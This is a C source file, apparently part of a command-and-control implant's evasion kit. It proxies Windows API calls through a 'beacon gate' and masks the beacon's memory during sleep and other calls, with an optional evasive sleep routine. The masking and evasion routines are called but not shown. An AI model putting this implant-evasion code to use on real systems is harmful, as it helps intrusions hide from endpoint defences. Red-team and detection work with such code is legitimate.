/**
* Execute beacon gate.
*
* @param PFUNCTION_CALL functionCall - A ptr to a FUNCTION_CALL struct
*        which encapsulates the function call to be executed.
*/
void BeaconGate(PFUNCTION_CALL functionCall)
{
	ULONG_PTR retValue = 0;
	int i = 0;

	/* Debugging info for target function. */
	DLOG("beacon_gate: target function ptr: %p\n", functionCall->functionPtr);
	DLOG("beacon_gate: target function enum: %d\n", functionCall->function);
	DLOG("beacon_gate: numOfArgs: %d\n", functionCall->numOfArgs);
	for (i = 0; i < functionCall->numOfArgs; i++)
	{
		DLOG("beacon_gate: arg %d: %p\n", i, functionCall->args[i]);
	}

	/* Call appropriate function ptr based on number of args.*/
	/* NB This is not a switch statement because it adds linker errors. */
	if (functionCall->numOfArgs == 0)
	{
		retValue = beaconGate(00)();
	}
	else if (functionCall->numOfArgs == 1)
	{
		retValue = beaconGate(01)(arg(0));
	}
	else if (functionCall->numOfArgs == 2)
	{
		retValue = beaconGate(02)(arg(0), arg(1));
	}
	else if (functionCall->numOfArgs == 3)
	{
		retValue = beaconGate(03) (arg(0), arg(1), arg(2));
	}
	else if (functionCall->numOfArgs == 4)
	{
		retValue = beaconGate(04) (arg(0), arg(1), arg(2), arg(3));
	}
	else if (functionCall->numOfArgs == 5)
	{
		retValue = beaconGate(05) (arg(0), arg(1), arg(2), arg(3), arg(4));
	}
	else if (functionCall->numOfArgs == 6)
	{
		retValue = beaconGate(06) (arg(0), arg(1), arg(2), arg(3), arg(4), arg(5));
	}
	else if (functionCall->numOfArgs == 7)
	{
		retValue = beaconGate(07) (arg(0), arg(1), arg(2), arg(3), arg(4), arg(5), arg(6));
	}
	else if (functionCall->numOfArgs == 8)
	{
		retValue = beaconGate(08) (arg(0), arg(1), arg(2), arg(3), arg(4), arg(5), arg(6), arg(7));
	}
	else if (functionCall->numOfArgs == 9)
	{
		retValue = beaconGate(09) (arg(0), arg(1), arg(2), arg(3), arg(4), arg(5), arg(6), arg(7), arg(8));
	}
	else if (functionCall->numOfArgs == 10)
	{
		retValue = beaconGate(10) (arg(0), arg(1), arg(2), arg(3), arg(4), arg(5), arg(6), arg(7), arg(8), arg(9));
	}

	functionCall->retValue = retValue;

	return;
}

void beacon_gate_wrapper(PBEACON_INFO info, PFUNCTION_CALL functionCall) {

	if (functionCall->bMask) {
		DLOGT("beacon_gate: masking\n");
		mask_beacon(info);
	}

	/* Beacon now calls directly into beacon gate for Sleep */
	if(functionCall->functionPtr == Sleep) {
		/* Decide how we want to handle the Sleep call */
#if EVASIVE_SLEEP
		evasive_sleep(info, (DWORD)arg(0));
#else
#if USE_WaitForSingleObject
		DLOG("Sleep for %lu milliseconds using WaitForSingleObject", (DWORD)arg(0));
		WaitForSingleObject(GetCurrentProcess(), (DWORD)arg(0));
#else
		DLOG("Sleep for %lu milliseconds using Sleep", (DWORD)arg(0));
		BeaconGate(functionCall);
#endif
#endif	
	}	
	else {
		/* NOTE: Pivot Beacons now call into beacon gate for WaitForSingleObject 
		* in addition to Sleep, so if you don't want that being handled by the 
		* call to BeaconGate, you should handle that here; for example by checking
		* the pointer: if (functionCall->functionPtr == WaitForSingleObject) { ... } 
		*/

		/* Check for ExitThread function and perform cleanup first */
		if (functionCall->function == EXITTHREAD) {
			cleanup_allocate_memory(info);
		}

		/* Beacon is now masked, execute function call. */
		DLOGT("sleep_mask: use beacon gate\n");
		BeaconGate(functionCall);
	}

	if (functionCall->bMask) {
		DLOGT("beacon_gate: unmasking\n");
		unmask_beacon(info);
	}
}
